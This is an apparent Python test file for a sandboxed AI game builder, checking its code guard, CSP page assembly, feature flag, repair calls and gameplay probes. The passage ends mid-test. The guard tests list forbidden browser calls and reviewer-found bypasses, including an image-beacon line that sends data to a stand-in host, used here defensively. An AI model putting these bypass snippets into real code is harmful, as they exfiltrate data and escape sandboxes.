"""The free-form game builder (omni_prod/game_free): the guard, the page, the switch, the prompt's agreement with the kit, the builder's
corrective call and repair, the probe step as the chain's game stage, and the worker's choice. No browser, no model call.
Mutations: tests/negative_controls/game_free.json. The browser half is tests/test_game_free_browser.py."""
from __future__ import annotations

import json
import os
import re
import types
import unittest
from pathlib import Path
from unittest import mock

from omni_prod.game_free import builder as B
from omni_prod.game_free import prompt as PR
from omni_prod.game_free.assemble import STUDIO, build_page
from omni_prod.game_free.flag import free_enabled, free_mode
from omni_prod.game_free.guard import check_code
from tests.fake_modules import fake_modules

ROOT = Path(__file__).resolve().parents[1]
SAMPLES = {n: (ROOT / f'omni_prod/game_free/samples/{n}.js').read_text(encoding='utf-8') for n in ('ski', 'penalty', 'hero')}
MINIMAL = "Studio.game({ title: 't', lang: 'en', texts: { start: 'Tap to play it now', win: 'w', lose: 'l' }, init: function (g) {}, update: function (g, dt, i) {}, draw: function (g, c) {} });"


def with_line(extra: str) -> str:
    return MINIMAL + '\n' + extra


class TheGuard(unittest.TestCase):
    def test_the_reference_games_and_a_minimal_game_pass(self):
        for name, code in SAMPLES.items():
            self.assertEqual(check_code(code), [], name)
        self.assertEqual(check_code(MINIMAL), [])

    def test_every_forbidden_thing_is_refused_with_its_line(self):
        cases = {
            'fetch("/x")': 'network', 'new XMLHttpRequest()': 'network', 'new WebSocket("x")': 'network', 'import("x")': 'network',
            'eval("1")': 'dynamic code', 'new Function("1")': 'dynamic code', 'setTimeout("x()", 1)': 'dynamic code',
            'document.cookie': 'belong to the kit', 'window.top.x': 'belong to the kit', 'location.href = "x"': 'belong to the kit',
            'localStorage.x': 'storage', 'indexedDB.open("x")': 'storage',
            'var r = Math.random();': 'Math.random', 'var t = Date.now();': 'clock', 'new Date()': 'clock', 'performance.now()': 'clock',
            'requestAnimationFrame(f)': 'kit runs the loop', 'setTimeout(function(){}, 5)': 'kit runs the loop', 'setInterval(f, 5)': 'kit runs the loop',
            'var u = "https://example.com/x.png";': None,        # a string: not code, see the next test
            'var i = new Image(); i.src = x; fetch(i)': 'network',
            'document.createElement("div")': 'page belongs to the kit', 'x.innerHTML = 1': 'page belongs to the kit',
            'new AudioContext()': 'g.sound',
        }
        for snippet, why in cases.items():
            got = check_code(with_line(snippet))
            if why is None:
                continue
            self.assertTrue(any(why in p and 'line 2' in p for p in got), f'{snippet!r}: {got}')

    def test_the_bypasses_the_reviewer_found_are_refused(self):
        # review of the free studio, 2026-12-12: each of these got through the first guard
        bypasses = ['var a = `${fetch(u)}`;', 'var a = `x${eval(q)}y`;', "new Image().src = 'https://evil.example/?d=' + 1;", "window['fe' + 'tch'](u);",
                    "document['cookie'];", "(function () {}).constructor('return 1')();", 'parent.postMessage(1, "*");', 'self.top.location = 1;',
                    'x.outerHTML = 1;', 'c.canvas.parentNode.appendChild(y);', "var q = /'/; fetch(u); var z = /'/;", 'window.__studio.hash = function () { return 1; };',
                    'var s = Studio.run(1);', 'var w = new Worker("x");']
        for code in bypasses:
            self.assertTrue(check_code(with_line(code)), code)

    def test_words_that_look_like_the_banned_ones_but_are_the_games_own_are_fine(self):
        fine = ["var parent = {x: 1}; parent.x = 2;", "var top = 5; top += 1;", "var self = {hp: 3}; self.hp -= 1;", "var screen = 1, spot = 2; var h = spot + screen;",
                "var s = 'fetch' + `a${1 + 2}b`; var r = /a\\/b/.test(s);", "var a = 4 / 2 / 1; var b = [1, 2].map(function (v) { return v / 2; });"]
        for code in fine:
            self.assertEqual(check_code(with_line(code)), [], code)

    def test_a_word_inside_a_text_or_a_comment_is_not_code(self):
        code = with_line("var a = 'לחצו fetch כדי לקפוץ'; // eval(Math.random()) in a comment\n/* Date.now() */ var b = \"setTimeout\";")
        self.assertEqual(check_code(code), [])

    def test_a_script_closing_tag_is_refused_even_inside_a_text(self):
        self.assertTrue(any('</script' in p for p in check_code(with_line("var s = '</script>';"))))
        self.assertTrue(any('<!--' in p for p in check_code(with_line("var s = '<!--';"))))

    def test_the_kit_call_must_be_there_exactly_once(self):
        self.assertTrue(any('Studio.game' in p for p in check_code('var x = 1;')))
        self.assertTrue(any('exactly once' in p for p in check_code(MINIMAL + '\n' + MINIMAL)))

    def test_size_is_bounded_and_empty_is_refused(self):
        self.assertTrue(any('at most' in p for p in check_code(MINIMAL + '\n// ' + 'x' * 60_000)))
        for empty in ('', '   ', None):
            self.assertEqual(check_code(empty), ['the game code is empty'])


class ThePage(unittest.TestCase):
    def test_the_page_is_the_kit_then_the_code_and_nothing_else_is_loaded(self):
        page = build_page(SAMPLES['ski'], title='מורד', lang='he')
        self.assertIn(STUDIO, page)
        self.assertIn(SAMPLES['ski'].strip(), page)
        self.assertLess(page.index(STUDIO), page.index(SAMPLES['ski'].strip()))
        self.assertNotRegex(page, r'<script[^>]+src=|<link[^>]+href=|@import|https?://')
        self.assertIn('dir="rtl"', page)
        self.assertIn('dir="ltr"', build_page(MINIMAL, title='t', lang='en'))

    def test_the_page_carries_its_own_wall_a_content_security_policy_with_no_network(self):
        page = build_page(MINIMAL, title='t', lang='en')
        csp = re.search(r'<meta http-equiv="Content-Security-Policy" content="([^"]+)"', page).group(1)
        for part in ("default-src 'none'", "connect-src 'none'", "frame-src 'none'", "form-action 'none'", "img-src 'self' data: blob:"):
            self.assertIn(part, csp)
        self.assertLess(page.index('Content-Security-Policy'), page.index('<script>'), 'the policy comes before any script')

    def test_the_title_is_escaped(self):
        self.assertIn('&lt;b&gt;', build_page(MINIMAL, title='<b>', lang='en'))

    def test_code_the_guard_refuses_is_not_put_in_a_page(self):
        with self.assertRaisesRegex(ValueError, 'refused'):
            build_page(with_line('fetch("x")'), title='t', lang='en')
        with self.assertRaises(ValueError):
            build_page(MINIMAL, title='t', lang='fr')


class TheSwitch(unittest.TestCase):
    def test_off_by_default_owner_only_and_nothing_else_is_a_value(self):
        from omni_prod.pricing import OWNER_ACCOUNT_ID
        self.assertEqual(free_mode({}), 'off')
        self.assertFalse(free_enabled(OWNER_ACCOUNT_ID, {}))
        self.assertTrue(free_enabled(OWNER_ACCOUNT_ID, {'OMNI_GAME_FREE': 'owner'}))
        self.assertFalse(free_enabled('usr_other', {'OMNI_GAME_FREE': 'owner'}))
        self.assertFalse(free_enabled(None, {'OMNI_GAME_FREE': 'owner'}))
        for bad in ('all', 'on', 'true', 'ownr'):
            with self.assertRaises(ValueError):
                free_mode({'OMNI_GAME_FREE': bad})


class ThePromptAgreesWithTheKit(unittest.TestCase):
    """The prompt is a promise about the kit. Every name it teaches must exist in studio.js, or the model writes code that fails."""
    def test_every_sound_name_in_the_prompt_is_a_preset(self):
        listed = re.search(r'names\s+((?:\w+\s+)+?)\s*;', PR.API) or re.search(r'with names ((?:\w+ )+)', PR.API)
        names = listed.group(1).split()
        self.assertGreaterEqual(len(names), 10)
        for n in names:
            self.assertRegex(STUDIO, rf'\b{n}\s*:\s*\[', n)

    def test_every_g_member_the_prompt_teaches_exists_in_the_kit(self):
        members = set(re.findall(r'\bg\.([a-zA-Z]+)\b', PR.API))
        self.assertGreaterEqual(len(members), 30)
        for m in members:
            self.assertRegex(STUDIO, rf'\bg\.{m}\b|\b{m}\s*:', m)

    def test_every_gfx_helper_and_ease_the_prompt_teaches_exists(self):
        for n in re.findall(r'g\.gfx\.([a-z]+)\(', PR.API):
            self.assertRegex(STUDIO, rf'\b{n}\s*:\s*function', n)
        for n in ('linear', 'in', 'out', 'inOut', 'outBack', 'outElastic', 'outBounce'):
            self.assertRegex(STUDIO, rf'\b{n}\s*:\s*function', n)

    def test_every_art_and_physics_name_the_prompt_teaches_exists_in_the_kit(self):
        art = (ROOT / 'omni_prod/game_free/art.js').read_text(encoding='utf-8')
        exported = set(re.findall(r'(\w+): \w+', art[art.index('window.StudioArt = {'):]))
        for n in set(re.findall(r'\bA\.([a-zA-Z]+)\b', PR.API)):
            self.assertIn(n, exported, f'A.{n}')
        phys = (ROOT / 'omni_prod/game_free/physics.js').read_text(encoding='utf-8')
        for n in ('tiles', 'moveBody', 'platformer', 'stepBody', 'overlap', 'ball'):
            self.assertIn(f'Studio.{n}', PR.API, n)
            self.assertRegex(STUDIO, rf'\b{n}: window\.StudioPhysics\.{n}', n)
        for n in ('character', 'blob', 'ball', 'tree', 'cloud', 'coin', 'star', 'block', 'flag', 'sky', 'hills', 'vignette'):
            self.assertIn(f'A.{n}', PR.API, n)
        for pose in ('idle', 'run', 'jump', 'fall', 'kick', 'celebrate', 'hurt'):
            self.assertIn(f"'{pose}'", art, pose)
            self.assertIn(pose, PR.API, pose)

    def test_the_four_scales_the_prompt_names_exist(self):
        for n in ('minor', 'major', 'pent', 'lydian'):
            self.assertRegex(STUDIO, rf'\b{n}\s*:\s*\[')

    def test_the_reference_games_use_only_names_the_prompt_teaches(self):
        taught = set(re.findall(r'\bg\.([a-zA-Z]+)\b', PR.API))
        art_taught = set(re.findall(r'\bA\.([a-zA-Z]+)\b', PR.API))
        for name, code in SAMPLES.items():
            used = set(re.findall(r'\bg\.([a-zA-Z]+)\b', code))
            self.assertLessEqual(used - taught - {'state', 'input'}, set(), name)
            self.assertLessEqual(set(re.findall(r'\bA\.([a-zA-Z]+)\b', code)) - art_taught, set(), name)
            self.assertLessEqual(set(re.findall(r'\bStudio\.(?!game)([a-zA-Z]+)\b', code)) - {'art', 'tiles', 'moveBody', 'platformer', 'stepBody', 'overlap', 'ball'}, set(), name)


class _Gateway:
    def __init__(self, *answers):
        self.answers, self.calls = list(answers), []

    def complete_json(self, **kw):
        self.calls.append(kw)
        return self.answers[min(len(self.calls), len(self.answers)) - 1]


def answer(code=MINIMAL, title='t', lang='en', notes='n'):
    return {'title': title, 'lang': lang, 'design_notes': notes, 'code': code}


class TheBuilder(unittest.TestCase):
    def state(self):
        s = B.FreeState(build_id='b1')
        s.request = 'a football game'
        return s

    def test_a_good_answer_is_one_call_and_a_repository_whose_page_is_the_assemblers(self):
        gw, s = _Gateway(answer()), self.state()
        patch = B.FreeGenerator(gw, s).generate(None)
        files = {f.path: f.content for f in patch}
        self.assertEqual(len(gw.calls), 1)
        self.assertEqual(files['index.html'], build_page(MINIMAL, title='t', lang='en'))
        self.assertEqual(files['game.js'], MINIMAL)
        self.assertEqual(json.loads(files['.omni/design.json'])['design_notes'], 'n')
        self.assertIn('football', gw.calls[0]['user'])
        self.assertEqual(gw.calls[0]['system'], PR.SYSTEM)

    def test_refused_code_gets_one_corrective_call_naming_the_problems(self):
        gw = _Gateway(answer(with_line('var r = Math.random();')), answer())
        B.FreeGenerator(gw, self.state()).generate(None)
        self.assertEqual(len(gw.calls), 2)
        self.assertIn('Math.random', gw.calls[1]['user'])
        self.assertIn('line 2', gw.calls[1]['user'])

    def test_every_model_call_asks_for_exactly_16000_tokens(self):
        # a model's answer is a whole game: 16000 tokens fits it; a typo to 1600000 would be refused by the provider or bill for it
        gw = _Gateway(answer(with_line('var r = Math.random();')), answer())
        B.FreeGenerator(gw, self.state()).generate(None)
        self.assertEqual([c['max_tokens'] for c in gw.calls], [16000, 16000])      # the first call and the corrective one

    def test_refused_twice_fails_out_loud_and_never_loops(self):
        gw = _Gateway(answer(with_line('fetch("x")')))
        with self.assertRaisesRegex(ValueError, 'refused twice'):
            B.FreeGenerator(gw, self.state()).generate(None)
        self.assertEqual(len(gw.calls), 2)

    def test_a_malformed_answer_is_refused_not_repaired(self):
        for bad in ({}, {'title': 't', 'lang': 'xx', 'code': MINIMAL}, {'title': '', 'lang': 'en', 'code': MINIMAL}, {'title': 't', 'lang': 'en', 'code': 5}, 'text'):
            with self.assertRaises(B.InvalidFreeGame, msg=repr(bad)):
                B._parse(bad)

    def test_a_lang_that_disagrees_with_the_games_own_is_refused(self):
        with self.assertRaisesRegex(B.InvalidFreeGame, 'not the lang in Studio.game'):
            B._parse(answer(lang='he'))

    def test_repair_sends_the_current_code_and_the_findings(self):
        gw, s = _Gateway(answer(), answer(MINIMAL + '\n// better')), self.state()
        B.FreeGenerator(gw, s).generate(None)
        B.FreeRepairer(gw, s).repair(spec=None, repo_summary={}, failures=[{'acceptance_id': 'A', 'message': 'input_ignored (phone): nothing changed'}])
        sent = json.loads(gw.calls[1]['user'])
        self.assertEqual(sent['current_code'], MINIMAL)
        self.assertIn('input_ignored', sent['findings'][0]['message'])
        self.assertIn('do not simplify', sent['instruction'])
        self.assertIn('// better', s.code)

    def test_repair_before_any_game_raises(self):
        with self.assertRaisesRegex(ValueError, 'nothing to repair'):
            B.FreeRepairer(_Gateway(answer()), self.state()).repair(spec=None, repo_summary={}, failures=[])


def _real_png() -> bytes:
    import io
    from PIL import Image
    out = io.BytesIO()
    Image.new('RGB', (16, 16), 'orange').save(out, format='PNG')
    return out.getvalue()


PNG = _real_png()
from omni_prod import game_studio_art as _GA
CARRIED = _GA.strip_photo(PNG, 'image/png')[0]          # a picture in the repository is the re-encoded one (no metadata)


class ThePhotos(unittest.TestCase):
    def test_a_photo_is_a_file_next_to_the_page_and_the_model_is_told_about_it(self):
        s = B.FreeState(build_id='b', photos=((PNG, 'image/png', 'a boy of six, smiling'),))
        s.request = 'a game with my son'
        gw = _Gateway(answer())
        files = {f.path: f.content for f in B.FreeGenerator(gw, s).generate(None)}
        self.assertIn('assets/148ai-photo-1.png', files)
        self.assertIn('window.__photos = ["assets/148ai-photo-1.png"]', files['index.html'])
        sent = json.loads(gw.calls[0]['user'])
        self.assertEqual(sent['customer_photos'][0]['shows'], 'a boy of six, smiling')
        self.assertIn('g.photo(0)', sent['customer_photos'][0]['use'])
        self.assertIn('Use every one', sent['photo_rule'])

    def test_no_photo_no_photo_text(self):
        s = B.FreeState(build_id='b')
        s.request = 'x'
        gw = _Gateway(answer())
        B.FreeGenerator(gw, s).generate(None)
        self.assertNotIn('customer_photos', json.loads(gw.calls[0]['user']))
        self.assertNotIn('window.__photos =', build_page(MINIMAL, title='t', lang='en'))

    def test_only_a_file_under_assets_named_like_the_platforms_is_a_photo_path(self):
        for bad in ('http://x/a.png', '../a.png', 'assets/evil.js', 'a.png', 'assets/148ai-photo-1.svg'):
            with self.assertRaises(ValueError, msg=bad):
                build_page(MINIMAL, title='t', lang='en', photos=(bad,))

    def test_photo_paths_come_in_order_and_ignore_other_files(self):
        repo = {'assets/148ai-photo-2.jpg': '', 'assets/148ai-photo-10.png': '', 'assets/148ai-photo-1.webp': '', 'assets/148ai-logo.png': '', 'index.html': ''}
        self.assertEqual(B.photo_paths(repo), ('assets/148ai-photo-1.webp', 'assets/148ai-photo-2.jpg', 'assets/148ai-photo-10.png'))

    def test_the_probe_step_hands_the_pictures_to_the_probe_as_bytes(self):
        s = B.FreeState(build_id='b', photos=((PNG, 'image/png', 'x'),))
        s.request = 'x'
        repo = {f.path: f.content for f in B._patch(s, ('t', 'en', 'n', MINIMAL))}
        seen = {}

        def probe(page, files=None):
            seen['files'] = files
            return {'ok': True, 'findings': [], 'measures': {}}
        self.assertTrue(B.FreeProbeExecutor(probe).execute(repository=repo, spec=None).passed)
        self.assertEqual(seen['files'], {'assets/148ai-photo-1.png': CARRIED})

    def test_a_picture_that_is_not_what_it_says_fails_before_any_browser(self):
        s = B.FreeState(build_id='b', photos=((PNG, 'image/png', 'x'),))
        s.request = 'x'
        repo = {f.path: f.content for f in B._patch(s, ('t', 'en', 'n', MINIMAL))}
        repo['assets/148ai-photo-1.png'] = 'not an envelope'
        rep = B.FreeProbeExecutor(lambda page, files=None: self.fail('must not run')).execute(repository=repo, spec=None)
        self.assertFalse(rep.passed)


class TheProbeStep(unittest.TestCase):
    def repo(self, code=MINIMAL):
        s = B.FreeState(build_id='b')
        s.request = 'x'
        return {f.path: f.content for f in B._patch(s, ('t', 'en', 'n', code))}

    def run_step(self, repo, probe=None):
        return B.FreeProbeExecutor(probe).execute(repository=repo, spec=None)

    def test_a_page_edited_by_hand_fails_before_any_browser(self):
        repo = self.repo()
        repo['index.html'] = repo['index.html'].replace('Tap to play it now', 'Tap to PLAY it now')
        self.assertNotEqual(repo['index.html'], self.repo()['index.html'])
        rep = self.run_step(repo, probe=lambda page: self.fail('the probe must not run'))
        self.assertFalse(rep.passed)
        self.assertIn('edited by hand', rep.failures[0].message)

    def test_what_the_platform_adds_to_a_page_is_not_a_hand_edit(self):
        # review of the free studio, 2026-12-12 (a blocker): the worker's share-preview transform adds og: tags to every build's page
        from omni_prod.share_preview import ensure_share
        repo = self.repo()
        shared = ensure_share(dict(repo))
        self.assertNotEqual(shared['index.html'], repo['index.html'])
        rep = self.run_step(shared, probe=lambda page, files=None: {'ok': True, 'findings': [], 'measures': {}})
        self.assertTrue(rep.passed, [f.message for f in rep.failures])

    def test_a_change_to_the_kit_script_or_the_games_script_is_still_a_hand_edit(self):
        repo = self.repo()
        for old, new in (('Tap to play it now', 'Tap to PLAY it now'), ("window.Studio = {", "window.Studio = { hacked: 1, ")):
            edited = dict(repo, **{'index.html': repo['index.html'].replace(old, new, 1)})
            self.assertNotEqual(edited['index.html'], repo['index.html'], old)
            rep = self.run_step(edited, probe=lambda page, files=None: self.fail('the probe must not run'))
            self.assertFalse(rep.passed, old)

    def test_a_pass_does_not_claim_the_game_scores_and_ends(self):
        s = B.FreeState(build_id='b')
        s.request = 'x'
        repo = {f.path: f.content for f in B._patch(s, ('t', 'en', 'n', MINIMAL))}
        stage = B.FreeProbeExecutor(lambda page, files=None: {'ok': True, 'findings': [], 'measures': {}})
        stage.check(repository=repo, spec=None, report=types.SimpleNamespace(passed=True, failures=(), tests_executed=1))
        row = stage.last_behavior
        self.assertEqual((row['status'], row['source']), ('PASS', 'game_probe'))
        self.assertNotIn('scores and ends', row['summary'])
        self.assertIn('free_probe', row['summary'])

    def test_the_stage_is_the_behaviour_layer_of_the_verification_group(self):
        from omni_prod.verification_group import layer_id
        self.assertEqual(layer_id(B.FreeProbeExecutor()), 'BEHAVIOR')

    def test_code_the_guard_refuses_fails_before_any_browser(self):
        repo = self.repo()
        repo['game.js'] = with_line('fetch("x")')
        rep = self.run_step(repo, probe=lambda page: self.fail('the probe must not run'))
        self.assertFalse(rep.passed)
        self.assertIn('refused', rep.failures[0].message)

    def test_a_passing_probe_is_a_pass_with_its_measures_as_the_log(self):
        rep = self.run_step(self.repo(), probe=lambda page: {'ok': True, 'findings': [], 'measures': {'computer': {'fps': 60}}})
        self.assertTrue(rep.passed)
        self.assertIn('free_probe', rep.build_log)

    def test_findings_become_failures_each_with_where_and_kind(self):
        rep = self.run_step(self.repo(), probe=lambda page: {'ok': False, 'measures': {}, 'findings': [
            {'kind': 'input_ignored', 'where': 'phone', 'message': 'no key changed the picture'}]})
        self.assertFalse(rep.passed)
        self.assertIn('input_ignored (phone): no key changed the picture', rep.failures[0].message)

    def test_a_probe_that_could_not_run_is_not_run_never_a_pass(self):
        def boom(page):
            raise RuntimeError('no chromium')
        rep = self.run_step(self.repo(), probe=boom)
        self.assertFalse(rep.passed)
        self.assertTrue(rep.failures[0].message.startswith('NOT_RUN'))

    def test_the_sandbox_script_is_the_probe_source_plus_a_main_and_its_result_parses(self):
        from omni_prod.game_free import probe as P
        src = P.sandbox_script()
        self.assertIn("probe_dir('.')", src)
        self.assertNotRegex(src, r'(?m)^from __future__')
        line = P.RESULT_PREFIX + json.dumps({'ok': True, 'findings': [], 'measures': {}})
        self.assertEqual(P.parse_result('noise\n' + line + '\n')['ok'], True)
        self.assertIsNone(P.parse_result(P.RESULT_PREFIX + '{"ok": 1}'))
        self.assertIsNone(P.parse_result('nothing'))


class TheWorkersChoice(unittest.TestCase):
    OWNER = None

    def engine(self, user, **env):
        from omni_prod.worker_tasks import game_engine_for

        class Jobs:
            def get_request(self, build_id):
                return {'user_id': user, 'build_contract': {'output_family': 'game'}}
        stage = types.SimpleNamespace(_verification_executor=lambda gw, game_stage=None: game_stage(types.SimpleNamespace()), _v28_pool=None)
        sandbox = types.SimpleNamespace(remote_executor_from_env=lambda: None)
        base = {k: v for k, v in os.environ.items() if not k.startswith('OMNI_GAME') and k != 'OMNI_OUTPUT_GAME'}
        with mock.patch.dict(os.environ, {**base, 'OMNI_OUTPUT_GAME': 'all', **env}, clear=True), \
                fake_modules({'omni_prod.investor_app': stage, 'omni_prod.remote_sandbox': sandbox}):
            return game_engine_for(Jobs(), 'bld_1', object(), gateway=types.SimpleNamespace(complete_json=lambda **k: {}))

    def test_the_owner_with_the_flag_gets_the_free_builder(self):
        from omni_prod.pricing import OWNER_ACCOUNT_ID
        eng = self.engine(OWNER_ACCOUNT_ID, OMNI_GAME_FREE='owner')
        self.assertIsInstance(eng.game_state, B.FreeState)

    def test_everyone_else_and_the_flag_off_keep_the_four_kind_builder(self):
        from omni_prod.game_kit.builder import GameState
        from omni_prod.pricing import OWNER_ACCOUNT_ID
        for user, env in ((OWNER_ACCOUNT_ID, {}), (OWNER_ACCOUNT_ID, {'OMNI_GAME_FREE': 'off'}), ('usr_other', {'OMNI_GAME_FREE': 'owner'})):
            eng = self.engine(user, **env)
            self.assertIs(type(eng.game_state), GameState, (user, env))


class TheEndCardCounter(unittest.TestCase):
    """An owner's first free-studio build (2026-12-15) said "stage 3 / 2" on its end card while every test passed."""

    def test_a_step_past_its_own_total_is_found(self):
        from omni_prod.game_free import probe as P
        self.assertEqual(P.counter_out_of_range('שלב 3 / 2'), ['3 / 2'])
        self.assertEqual(P.counter_out_of_range('Level 10/9 done'), ['10 / 9'])
        self.assertEqual(P.counter_out_of_range('wave 4 / 3 and wave 2 / 3'), ['4 / 3'])

    def test_the_other_forms_of_a_counter_are_found(self):
        from omni_prod.game_free import probe as P
        self.assertEqual(P.counter_out_of_range('הגעת לשלב 3 / 2.'), ['3 / 2'])          # before a full stop
        self.assertEqual(P.counter_out_of_range('גל 5 מתוך 1'), ['5 / 1'])
        self.assertEqual(P.counter_out_of_range('wave 5 of 1'), ['5 / 1'])
        self.assertEqual(P.counter_out_of_range('level \u200f3\u200e / 2'), ['3 / 2'])      # direction marks are not text
        self.assertEqual(P.counter_out_of_range('stage \u20663 / 2\u2069'), ['3 / 2'])

    def test_dates_scores_and_a_zero_total_are_not_counters(self):
        from omni_prod.game_free import probe as P
        for text in ('31/12', 'Score 150/100', 'ניקוד 150/100', 'stage 3 / 0', 'level 5 / 05', 'ended 31/12/2026'):
            self.assertEqual(P.counter_out_of_range(text), [], text)

    def test_what_the_player_sees_decides(self):
        from omni_prod.game_free import probe as P
        rows = [{'a': '2', 'b': '3', 'left_first': False, 'context': 'שלב '}]        # logical 2 / 3 drawn as "3 / 2": the player sees a step past its total
        self.assertEqual(P.visual_counter_out_of_range(rows), ['3 / 2'])
        rows = [{'a': '3', 'b': '2', 'left_first': False, 'context': 'שלב '}]        # logical 3 / 2 drawn as "2 / 3": the player sees an honest counter
        self.assertEqual(P.visual_counter_out_of_range(rows), [])
        self.assertEqual(P.visual_counter_out_of_range([{'a': '31', 'b': '12', 'left_first': True, 'context': 'ended '}]), [])

    def test_honest_words_are_not_findings(self):
        from omni_prod.game_free import probe as P
        for text in ('שלב 2 / 3', 'Stage 3 / 3', 'score 5 / 10', '12/25/2024', '3/2/1', '1.5 / 1', '0 / 0', '', None):
            self.assertEqual(P.counter_out_of_range(text), [], text)


class TheMovementControlOfTheBrief(unittest.TestCase):
    """The owner's second screenshot: the brief asked for movement with a joystick and the game showed two round buttons only. A word check on the brief that fails the step
    (the model is asked to add the control); the words are anchored, so look-alike words are not a joystick, and a negated mention is not judged."""

    def result(self, move, stick_visible=False, buttons=2):
        return {'measures': {'phone': {'controls': {'move': move, 'buttons': buttons, 'pointer': None, 'stick_visible': stick_visible}}}}

    def test_a_brief_that_asks_for_a_joystick_needs_one_on_the_phone(self):
        from omni_prod.game_free import probe as P
        for brief in ("משחק עם ג'ויסטיק", 'משחק עם גויסטיק', 'עם ג\u2019ויסטיק', 'עם ג\u05f3ויסטיק', "הזזה בג'ויסטיק", 'a game with a joystick', 'with a D-pad', 'a D pad game',
                      'כפתורי כיוון', 'מקשי חצים', 'בכפתורי החצים', 'use arrows to move', 'לזוז עם מקשי החצים'):
            found = P.missing_move_control(brief, self.result(None))
            self.assertEqual([f['kind'] for f in found], ['missing_move_control'], brief)
            self.assertIn("move: 'stick'", found[0]['message'])

    def test_look_alike_words_and_negations_are_not_judged(self):
        from omni_prod.game_free import probe as P
        for brief in ('משחק ריצה: לוחצים על המסך כדי לקפוץ', 'משחק חצים', 'קשת וחצים', 'לחצו על הכפתור', "בלי ג'ויסטיק", 'ללא כפתורי כיוון', 'no joystick', 'without a joystick',
                      'not a D-pad', 'a plain football game', ''):
            self.assertEqual(P.missing_move_control(brief, self.result(None)), [], brief)

    def test_a_negation_carries_through_its_clause_and_through_or(self):
        from omni_prod.game_free import probe as P
        for brief in ("לא רוצה ג'ויסטיק", "לא רוצה שום אף ג'ויסטיק", "אני לא צריך ג'ויסטיק", "בלי שום ג'ויסטיק", "בלי ג'ויסטיק או כפתורי כיוון", "ללא ג'ויסטיק ולא כפתורי כיוון", 'no joystick or d-pad',
                      "I don't want a joystick", 'I don\u2019t want a joystick', 'without a joystick or arrow keys', 'never a D-pad', "בלי ג'ויסטיקים",
                      'neither a joystick nor a d-pad', "אין צורך בג'ויסטיק", "לא חייב ג'ויסטיק", 'no need for a joystick', "don't add a joystick", 'cannot use a joystick'):
            self.assertEqual(P.missing_move_control(brief, self.result(None)), [], brief)

    def test_a_negation_does_not_leak_past_its_clause_or_into_look_alikes(self):
        from omni_prod.game_free import probe as P
        for brief in ("קבלי ג'ויסטיק", "בלי כפתורים, עם ג'ויסטיק", "בלי חצים אבל עם ג'ויסטיק", "לא רק ג'ויסטיק", 'not only a joystick', "עם ג'ויסטיק ובלי כפתורי כיוון", 'no buttons but a joystick',
                      'a game with a joystick. no sound'):
            self.assertEqual(len(P.missing_move_control(brief, self.result(None))), 1, brief)

    def test_a_negator_that_is_not_right_before_the_word_does_not_hide_the_request(self):
        """The review of #774: a negator anywhere earlier in the clause skipped real requests that main still judged."""
        from omni_prod.game_free import probe as P
        for brief in ("משחק לא קשה לילדים עם ג'ויסטיק", "בלי פרסומות ועם ג'ויסטיק", "משחק ריצה אין סופי עם ג'ויסטיק", "המטרה היא לא ליפול וזזים עם ג'ויסטיק",
                      "לא רוצה כפתורים רגילים רוצה ג'ויסטיק", "בלי פיצ'רים מיותרים עם ג'ויסטיק", "אין לי בעיה עם ג'ויסטיק", "שלב בלי אויבים ואחר כך עם ג'ויסטיק",
                      'a game with no ads and a joystick', 'a non-stop runner with a joystick', 'not too hard with a joystick', 'it should not be boring and should have a joystick',
                      'never stop running and use a joystick', 'I do not mind a joystick', "I don't mind a joystick",
                      "לא. ג'ויסטיק", "לא, ג'ויסטיק", "no, a joystick", "לא רוצה שום אף בכלל ג'ויסטיק"):
            self.assertEqual(len(P.missing_move_control(brief, self.result(None))), 1, brief)

    def test_only_or_and_nor_carry_a_negation_to_the_next_word(self):
        """The review of #774: a comma, "and", "also", "instead" or "only" must not carry a negation: the game would pass with no control."""
        from omni_prod.game_free import probe as P
        for brief in ("בלי מקשי חצים, ג'ויסטיק בלבד", 'without a d-pad and joystick instead', "בלי כפתורי כיוון, ג'ויסטיק", "בלי ג'ויסטיק, כפתורי כיוון", 'no d-pad, joystick',
                      'no d-pad, also joystick', 'no d-pad and a joystick', "בלי חצים וגם ג'ויסטיק"):
            self.assertEqual(len(P.missing_move_control(brief, self.result(None))), 1, brief)
        for brief in ("בלי ג'ויסטיק או כפתורי כיוון", 'no joystick or d-pad', 'neither a joystick nor a d-pad'):
            self.assertEqual(P.missing_move_control(brief, self.result(None)), [], brief)

    def test_the_real_step_refuses_those_briefs_too(self):
        for brief in ("משחק לא קשה לילדים עם ג'ויסטיק", "בלי פרסומות ועם ג'ויסטיק", 'a game with no ads and a joystick', "I don't mind a joystick"):
            s = B.FreeState(build_id='b')
            s.request = brief
            repo = {f.path: f.content for f in B._patch(s, ('t', 'en', 'n', MINIMAL))}
            stage = B.FreeProbeExecutor(lambda page, files=None: dict({'ok': True, 'findings': []}, **self.result(None)))
            stage.state = s
            self.assertFalse(stage.execute(repository=repo, spec=None).passed, brief)

    def test_a_negation_after_the_word_is_still_judged_a_known_gap(self):
        from omni_prod.game_free import probe as P
        self.assertEqual(len(P.missing_move_control("ג'ויסטיק? לא, רק נגיעה", self.result(None))), 1)

    def test_plurals_and_spelling_variants_are_found(self):
        from omni_prod.game_free import probe as P
        for brief in ('two joysticks', 'with d-pads', "שני ג'ויסטיקים", 'ג\u05f4ויסטיק', 'ג\u02bcויסטיק', 'ג\u2019ויסטיק', 'חיצי כיוון', 'כפתור כיוון', 'כפתורי כיוון',
                      'arrows on the screen', 'arrows on screen', 'a thumbstick'):
            self.assertEqual(len(P.missing_move_control(brief, self.result(None))), 1, brief)

    def test_the_words_are_anchored_on_both_sides(self):
        from omni_prod.game_free import probe as P
        for brief in ("אצג'ויסטיק", "ג'ויסטיקון", 'rejoystick', 'joystickx', 'xdpad', 'כפתורי כיוונון', 'אכפתורי כיוון'):
            self.assertEqual(P.missing_move_control(brief, self.result(None)), [], brief)

    def test_what_meets_the_request(self):
        from omni_prod.game_free import probe as P
        self.assertEqual(P.missing_move_control("עם ג'ויסטיק", self.result('stick', True)), [])
        self.assertEqual(P.missing_move_control('a joystick', self.result('dpad', False, 4)), [])
        self.assertEqual(len(P.missing_move_control('joystick', self.result('stick', False, 0))), 1)           # a declared stick the child cannot see is not a joystick
        self.assertEqual(len(P.missing_move_control('a joystick', self.result('lr', False, 2))), 1)          # left/right buttons are not a joystick
        self.assertEqual(P.missing_move_control('כפתורי כיוון', self.result('lr', False, 2)), [])            # but they are direction buttons

    def test_the_step_refuses_a_game_that_misses_it_and_names_the_fix(self):
        s = B.FreeState(build_id='b')
        s.request = "משחק ירי עם ג'ויסטיק"
